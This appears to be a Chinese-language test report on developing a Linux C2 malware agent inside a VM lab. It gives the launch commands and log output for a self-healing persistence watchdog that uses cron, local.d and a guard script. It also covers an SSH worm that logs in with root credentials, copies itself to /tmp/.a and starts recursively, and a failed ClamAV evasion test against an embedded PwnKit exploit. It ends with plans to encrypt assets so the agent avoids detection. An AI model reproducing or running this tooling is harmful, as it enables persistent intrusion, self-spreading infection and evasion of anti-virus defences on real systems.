# Linux 靶机实测报告：selfheal / autospread / ClamAV

测试日期：2027-01-02（宿主本地时间）
环境：Windows 宿主 + QEMU TCG 便携版，持久盘 Alpine Linux 3.25 x86_64（2 vCPU / 2 GiB RAM / ext4 `/dev/vda3`），C2 运行在宿主 `127.0.0.1:1995/8443`，VM 通过 QEMU user-mode 网关 `10.0.2.2:1995` 回连。
对象：`artifacts/agent-selfheal-linux-amd64`、`artifacts/agent-autospread-linux-amd64`、`artifacts/agent-stealth-linux-amd64`、`artifacts/agent-bootstrapped-linux-amd64`（均已嵌入实验 enrollment/pin，未在报告记录明文）。

## 1. selfheal 自愈守护：通过

启动：

```sh
nohup /root/agent-selfheal -agent-id vm-persist-1 -heartbeat 10s -log-level info \
  -enable-post-exploit -post-exploit-roots /root,/tmp,/etc/cron.d >>/root/agent-selfheal.log 2>&1 &
```

结果：

- 进程结构：guardian PID 2338（PPID 1）+ child PID 2348（`-child`，PPID 2338）。
- C2 `GET /api/v1/agents`：`vm-persist-1` online；日志 `agent registered ... session_id=... heartbeat=10s`。
- 自动安装：
  - `/root/atomic-agent-guard.sh` mode 0700
  - `/etc/local.d/atomic-agent.start` mode 0755
  - `/var/spool/cron/crontabs/root` 包含 managed block，mode 0600
  - `/run/atomic-lab/lock-<hash>.lock`、`/run/atomic-lab/atomic-agent.pid`
- **杀 child 自动恢复**：`kill -9 2348` 后日志 `watchdog: child exited; restarting pid=2348 exit_code=-1 ran=10.62s restart_in=1s`，新 child PID 2385 启动并重新注册 C2（新 session_id）。
- **删启动脚本自愈**：`rm -f /root/atomic-agent-guard.sh`，healer 约 30 秒内重建（`self-heal: artifact ensured path=/root/atomic-agent-guard.sh action=created`），权限恢复 `-rwx------`。
- **单实例锁**：同 `-agent-id vm-persist-1` 启动第二个实例立即退出，`second_exit=3`，guardian/child 未被踢。
- **本地卸载**：`/root/agent-selfheal -uninstall -selfheal-name atomic-agent` 输出 `stopped_pid=2338 registry_removed=true`，guard 脚本、`/etc/local.d/atomic-agent.start`、crontab managed block 均被删除，其他 crontab 条目保留，`ps` 中无 agent-selfheal 残留。

未在本轮完成：真 `reboot` 后由 OpenRC `local.d`/BusyBox crond 自动拉起（跨重启需再测）。

## 2. autospread 递归自传播：通过（父→子一代）

VM 内测试配置（已脱敏）：

```json
{
  "enabled": true,
  "allowed_cidrs": ["127.0.0.2/32"],
  "protected_ips": [],
  "ports": [22],
  "protocols": ["ssh"],
  "interval_sec": 3600,
  "interval_jitter_percent": 0,
  "scan_timeout_ms": 1500,
  "start_timeout_ms": 5000,
  "target_timeout_sec": 40,
  "max_concurrency": 1,
  "max_targets_per_round": 1,
  "retry_cooldown_sec": 3600,
  "max_retry_cooldown_sec": 3600,
  "credential_mode": "explicit",
  "credentials": [{"username": "root", "password": "<lab-only redacted>"}],
  "artifact": "self",
  "remote_path": "/tmp/.a",
  "start_cmd": "chmod 0600 {{remote_config}}; chmod 0700 {{remote_path}}; nohup {{remote_path}} -autospread-config {{remote_config}} >/dev/null 2>&1 & echo $!"
}
```

启动父进程：

```sh
nohup /root/agent-autospread -autospread-config /root/autospread-test.json \
  -agent-id spread-parent -heartbeat 10s -log-level info >/root/autospread-parent.log 2>&1 &
```

结果：

- C2 出现 `spread-parent` online。
- 父日志：
  - `autospread starting targets=1`
  - `propagation login succeeded ... target=127.0.0.2:22 user="root" credential_id="autospread-explicit-1"`
  - `autospread round complete ... total_targets=1 eligible=1 planned=1 tried=1 success=1 failed=0 skipped=0`
- VM 内实际产物：
  - `/tmp/.a` 大小 14,090,400 字节，SHA-256 `eb206612dae3fe55902208dcc6a4bad505b6b7947b4d46f7d9e35627881c672b`，与父本 `/root/agent-autospread` 完全一致，mode 0700。
  - `/tmp/.a.json` 大小 684 字节，mode 0600。
  - 子进程 PID 2464：`/tmp/.a -autospread-config /tmp/.a.json` 已在运行。
- C2 agent 列表新增随机 ID `agent-4fed2e6b30504ecbd4185b1f5f961dcd`，状态 online；当时 online_count=3（vm-persist-1、spread-parent、子代）。

说明/限制：

- 验证了 artifact+config 双上传、`artifact:"self"` 自复制、子代自动带 `-autospread-config` 启动并回连 C2 的**一代递归闭环**。
- 为避免在 loopback 上无限自我递归，`interval_sec=3600`，观察到子代上线后即手动杀掉 parent 与 `/tmp/.a` 子进程；未验证多代持续扩散。
- 完整 autospread 产物约 14 MB，超过 Telnet connector 4 MiB 上传上限，该闭环仅在 SSH 通道实测；Telnet 需更小的专用载荷。

## 3. ClamAV 免杀测试：未通过

在 Alpine VM 内安装 `clamav-1.4.7-r0`，`freshclam` 更新：`main.cvd` 84.9 MB（v63，3,287,027 sigs）、`daily.cvd` 22.4 MB（v28228，355,831 sigs）、`bytecode.cvd`（v339）。逐文件 `clamscan --no-summary --stdout` 结果：

| 文件 | ClamAV 结果 |
|---|---|
| `/root/agent`（完整版） | `Unix.Exploit.CVE_2021_4034-9951523-0 FOUND` |
| `/root/agent-selfheal` | `Unix.Exploit.CVE_2021_4034-9951523-0 FOUND` |
| `/root/agent-autospread` | `Unix.Exploit.CVE_2021_4034-9951523-0 FOUND` |
| `/root/agent-stealth` | `Unix.Exploit.CVE_2021_4034-9951523-0 FOUND` |
| `/tmp/.a`（autospread 子代） | `Unix.Exploit.CVE_2021_4034-9951523-0 FOUND` |

结论：

- 当前所有 full Linux Agent 构建（包括 stealth / selfheal / autospread 版本）都会被 ClamAV 静态签名命中，**尚无免杀效果**。
- 命中的是内嵌 PwnKit（CVE-2021-4034）gconv 提权资产；`agent-stealth` 的 memfd/进程名伪装是运行期行为，不能规避磁盘文件签名扫描。
- 后续降低查杀的方向：剔除/加密内嵌提权资产（如 `atomiccore` / `stressonly` 这类不含 PwnKit 的轻量构建），或把提权资产改为加密/按需释放；改完后需重新用 ClamAV 复测。
- 本轮 `agent-stealth` 未在 VM 内实际运行 memfd 测试（仅扫描了磁盘文件）；selfheal 与 autospread 已实测通过。

## 4. 清理

测试结束后已运行 `-uninstall` 卸载 selfheal，关闭 QEMU VM 与 C2 进程；ClamAV 及其病毒库保留在持久 VM 磁盘中供后续复测。所有凭据仅保留在本机 `lab-credentials.txt`（未提交）。
